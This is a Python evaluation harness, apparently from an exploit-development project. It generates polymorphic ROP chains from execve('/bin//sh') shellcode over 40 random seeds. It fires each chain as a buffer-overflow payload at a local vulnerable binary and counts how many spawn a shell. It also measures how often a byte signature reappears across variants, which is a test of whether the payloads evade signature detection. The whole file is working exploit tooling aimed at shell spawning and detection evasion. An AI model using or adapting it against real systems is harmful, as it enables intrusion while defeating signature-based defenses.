"""
M8 (continued): polymorphism verification/evaluation harness for
shellcode_to_rop, mirroring polymorphism_test.py's approach for
execve_chain.py. Reuses shellcode_demo.py's own build_shellcode(DATA) --
the same hand-written execve("/bin//sh") shellcode M4 was verified
against -- so the shellcode itself is held fixed across every seed and
only shellcode_to_rop's gadget-selection randomness varies, same
discipline as the M2 harness.
"""
import hashlib
import os
import random
import shutil
import tempfile

from pwn import process

from offset_finder import find_offset
from shellcode_demo import build_shellcode, DATA
from shellcode_to_rop import shellcode_to_rop
from execve_chain import ChainError

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
BINARY = os.path.abspath(os.path.join(SCRIPT_DIR, '..', 'targets', 'vuln3-32'))
N = 40


def run_payload(payload):
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        local_binary = os.path.join(scratch_dir, os.path.basename(BINARY))
        shutil.copy(BINARY, local_binary)
        os.chmod(local_binary, 0o755)
        os.chdir(scratch_dir)
        with open('variant_payload', 'wb') as f:
            f.write(payload)
        p = process([local_binary, 'variant_payload'])
        p.sendline(b'id')
        p.sendline(b'exit')
        try:
            output = p.recvall(timeout=3)
        except EOFError:
            output = b''
        crash_info = None
        rc = p.poll()
        if rc is not None and rc < 0:
            try:
                core = p.corefile
                crash_info = (core.eip, core.fault_addr)
            except Exception:
                crash_info = None
        p.close()
        return output, crash_info
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


def main():
    offset = find_offset(BINARY)
    print(f"offset = {offset}")
    shellcode = build_shellcode(DATA)
    print(f"shellcode fixed across all seeds: {len(shellcode)} bytes")

    chains = []
    for seed in range(N):
        rng = random.Random(seed)
        try:
            chain = shellcode_to_rop(BINARY, shellcode, rng=rng)
        except ChainError as e:
            print(f"seed {seed}: ChainError: {e}")
            continue
        chains.append((seed, chain))

    hashes = {}
    signature = chains[0][1][:8] if chains else b''
    signature_hits = 0
    success_count = 0

    for seed, chain in chains:
        h = hashlib.sha256(chain).hexdigest()
        hashes.setdefault(h, []).append(seed)

        if signature in chain:
            signature_hits += 1

        payload = b'A' * offset + chain
        output, crash_info = run_payload(payload)
        ok = b'uid=' in output
        success_count += int(ok)
        tag = 'OK' if ok else 'FAILED'
        crash_str = f"  EIP=0x{crash_info[0]:08x} fault=0x{crash_info[1]:08x}" if crash_info else ""
        print(f"seed {seed:3d}: chain={len(chain):4d} bytes  hash={h[:12]}  {tag}{crash_str}")

    print()
    print(f"{len(chains)} variants generated")
    print(f"{len(hashes)}/{len(chains)} distinct byte-level variants")
    print(f"{success_count}/{len(chains)} functionally correct (spawned a shell)")
    print(f"variant #1's first-8-bytes window reappears in "
          f"{signature_hits}/{len(chains)} variants (including itself)")


if __name__ == '__main__':
    main()
